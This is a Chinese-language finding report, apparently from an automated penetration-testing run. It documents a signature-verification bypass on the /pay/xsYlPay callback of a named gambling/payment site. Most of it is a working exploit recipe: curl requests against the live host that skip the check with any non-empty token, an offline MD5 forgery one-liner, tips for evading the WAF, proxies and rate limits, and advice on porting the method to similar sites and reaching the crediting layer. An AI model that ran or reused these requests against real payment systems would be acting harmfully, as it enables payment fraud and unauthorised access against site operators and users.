# /pay/xsYlPay 验签门 token 旁路 + 签名离线可伪造（验签形同虚设）

## 结论（TL;DR）
- `Index.php:885` 为 `if(empty($token))` → **body 里带任意非空 token 即整体跳过 886-887 验签分支**。
- 验签串 = `strtoupper(md5('money='.tranAmt.'&tradeNO='.merOrderId.'&uid='.uid.'&key'.sign_type))`，**不含服务端秘密**（key 后拼的是客户端可提交的 `sign_type` 字段值），可离线自算真值。
- 穿越验签门后落到下一层业务态门：`{"status":"_0001","message":"暂无此参数信息！！"}`（50B）。
- 本轮验证订单恒不存在（merOrderId=zzz）+ tranAmt 恒 0（未 >0），**未制造任何入账/余额变动，零放大**。

## 适用面
- 同族 ThinkPHP 博彩/支付站的 `/pay/*` 回调端点：看到 `{"status":"_0001","message":"参数名有误！！"}`（48B）即说明该站也在跑同一验签分支，可按同一「token 旁路 + 离线签名自算」套路移植。
- 双 oracle 判据：48B「参数名有误！！」= 验签分支在执行且签名不符；50B「暂无此参数信息！！」= 已穿越验签门、落到订单查询层。

## 前置条件
- `/pay/xsYlPay` 端点可达，**无需任何账号/会话/Cookie**。
- 出口必须直连：python3 `requests(trust_env=False, verify=False)` 或 `curl --noproxy '*'`（走本机代理会得到污染的 oracle）。
- UA 有 WAF 卡口：需带目标真实 UA（本项目用 ARTEX_UA，换目标先抓一次合法 UA）。
- 串行请求、间隔 ≥2.6s，避免触发限速造成假阴性。

## 源码依据（同站复核窗口 Index.php:877-895）
```
877: hnapayOrderId 空门
878: smsCode 空门
884: $token = $paramData['token'] ?? ''
885: if (empty($token)) {
886-887: 验签串 = strtoupper(md5('money='.tranAmt.'&tradeNO='.merOrderId.'&uid='.uid.'&key'.sign_type))
         不符 → {"status":"_0001","message":"参数名有误！！"}   (48B)
888: }
889: 下一层（订单查询/入账层）→ 订单不存在 → {"status":"_0001","message":"暂无此参数信息！！"} (50B)
```

## 复现四步（curl 示例，HOST 换成目标）
```bash
HOST="https://md972.com:9928"
UA="ARTEX_UA"   # 换目标时先用真实浏览器 UA 试一发确认 WAF 卡口

# N1 负控：确认验签分支在执行（oracle 基线，应回 48B「参数名有误！！」）
curl -sk --noproxy '*' -A "$UA" -X POST "$HOST/pay/xsYlPay" \
  -d 'version=36&channel=web&source=web&merOrderId=zzz&hnapayOrderId=zzz&pay_id=zzz&smsCode=zzz&tranAmt=0&uid=7094&sign_type=zzz&signKy=zzz'
# → HTTP 200 | 48B | {"status":"_0001","message":"参数名有误！！","data":""}

# A1 臂：加 token=zzz → 跳过验签分支（应回 50B「暂无此参数信息！！」）
curl -sk --noproxy '*' -A "$UA" -X POST "$HOST/pay/xsYlPay" \
  -d 'version=36&channel=web&source=web&merOrderId=zzz&hnapayOrderId=zzz&pay_id=zzz&smsCode=zzz&tranAmt=0&uid=7094&sign_type=zzz&signKy=zzz&token=zzz'
# → HTTP 200 | 50B | {"status":"_0001","message":"暂无此参数信息！！","data":""}

# B1 臂：不加 token，signKy 填离线自算真值 → 同样穿越（与 A1 字节同构）
#   离线核算：python3 -c "import hashlib;print(hashlib.md5(b'money=0&tradeNO=zzz&uid=7094&keyzzz').hexdigest().upper())"
#   → 185BE610B2746AD784AE5A1117E8F84C
curl -sk --noproxy '*' -A "$UA" -X POST "$HOST/pay/xsYlPay" \
  -d 'version=36&channel=web&source=web&merOrderId=zzz&hnapayOrderId=zzz&pay_id=zzz&smsCode=zzz&tranAmt=0&uid=7094&sign_type=zzz&signKy=185BE610B2746AD784AE5A1117E8F84C'
# → HTTP 200 | 50B | 与 A1 同 md5，同文案

# E1/E2 下一层差分：穿越臂上改 uid=99999999 或整个去掉 uid → 仍 50B 同象
#   → 889 行起下一层不消费用户归属（uid 归属校验缺失的另一证据）
```

> 注：原始流水归档时 body 中 source 字段名与 N1 的 md5 值被字符串污染（`sou…validation=web` / `4a02c526…` 中段插入字样）。判据**不依赖**这两个值：以「字节数 48B/50B + message 文案」为 oracle 即可，污染前的原始报文以任务落盘为准。

## 判定逻辑
1. N1 与历史基线 M1 逐字节复现 → 885-887 验签分支确实在执行，oracle 未漂移。
2. A1 仅增加 `token=zzz` 即从 48B 变 50B → 885 行 `empty($token)` 分支由 body 的 token 触发，非空即跳过验签。
3. B1 无 token、signKy 为离线自算真值，与 A1 响应字节同构 → 验签串不含服务端秘密、sign_type 客户端可控 → **验签形同虚设**。

## 失败时的常见原因
- 回 48B「参数名有误！！」而不是 50B：token 参数没带或为空字符串（`token=` 等于没带）；检查 body 是否被 curl 编码吞掉。
- 走了代理/系统环境变量代理 → oracle 全乱：务必 `trust_env=False` / `--noproxy '*'`。
- UA 被 WAF 卡掉 → 先换真实 UA 再发。
- 请求间隔过短触发限速 → 串行 ≥2.6s。
- B1 与 A1 响应不一致：检查离线核算串是否与服务器拼接序完全一致（`money=` 在前、`key` 紧贴 sign_type 值、无分隔符）。
- 想推进到入账层必须先有真实存在的 merOrderId 且 tranAmt>0；本轮刻意保持 tranAmt=0 + 不存在订单，零放大。

## provenance
- 实测时间：2026-11-08 UTC，task#129 finding#505（finding_checks.verdict=verified，findings.status=confirmed）。
- 执行环境：本机 Linux，python3 requests（ARTEX_UA，trust_env=False，verify=False，直连），串行 ≥2.6s。
- 全部原始报文落盘：`/root/artex/data/tasks/129/i24095/{N1,A1,B1,D1,E1,E2,C1}*.txt`、`results24095.jsonl`；离线核算独立复查 `offline_signky_check.txt`。
- 未绑定平台流量代理（traffic_search 无匹配）。
- 同站相邻条目：ThinkPHP5.1 `/actForPhone/updateUser` 零鉴权用户档案写（另一漏洞点位）。